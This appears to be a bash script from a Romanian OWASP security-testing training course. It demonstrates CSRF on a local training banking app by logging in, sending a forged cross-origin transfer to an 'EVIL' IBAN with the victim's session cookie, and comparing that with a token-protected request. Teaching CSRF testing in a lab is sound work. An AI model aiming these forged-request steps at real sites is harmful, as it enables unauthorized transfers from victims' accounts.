#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 6 · CSRF pe POST /transfers: cookie-ul, cererea cross-site, token-ul
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
# Payload-uri de DETECȚIE, non-distructive (alert(document.domain)); paginile „atacatorului” sunt servite de laborator.
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'curl -s -o /dev/null -D - -X POST "$BASE/api/v1/auth/login" -H '\''Content-Type: application/json'\'' -d '\''{"email":"alice@alpha.finpulse.test","password":"Alpha#2026"}'\'' | grep -i '\''^set-cookie'\'' | sed -E '\''s/fp_session=[^;]+/fp_session=<JWT>/; s/Expires=[^;]+/Expires=<data>/'\'''
step 'TOKEN=$(login alice@alpha.finpulse.test '\''Alpha#2026'\'')'
step 'curl -s -X POST "$BASE/transfers" -H "Cookie: fp_session=$TOKEN" -H "Origin: http://127.0.0.1:9999" --data '\''amount=999&toIban=RO66EVIL0000000000000666'\'' -w '\''\nHTTP %{http_code}\n'\'' | grep -oE '\''Transferul [0-9]+:[^<]*|"error".*|HTTP [0-9]+'\'''
step 'curl -s "$BASE/api/v1/transfers" -H "Authorization: Bearer $TOKEN" | jq -c '\''{total, items: [.items[] | {id, amount, toIban, origin}]}'\'''
step 'CSRF=$(curl -s "$BASE/transfers" -H "Authorization: Bearer $TOKEN" | grep -o '\''name="csrf_token" value="[0-9a-f]*"'\'' | cut -d'\''"'\'' -f4); echo "csrf_token: ${CSRF:-(lipsește – formularul nu are token)}" | sed -E '\''s/[0-9a-f]{48}/<48 hex>/'\'''
step 'curl -s -X POST "$BASE/transfers" -H "Cookie: fp_session=$TOKEN; fp_csrf=$CSRF" --data "amount=10&toIban=RO49AAAA1B31007593840000&csrf_token=$CSRF" -w '\''\nHTTP %{http_code}\n'\'' | grep -oE '\''Transferul [0-9]+:[^<]*|"error".*|HTTP [0-9]+'\'''
step 'curl -s "$BASE/__lab/evil/csrf.html" | grep -oE '\''<form[^>]*>|<input[^>]*>'\'''
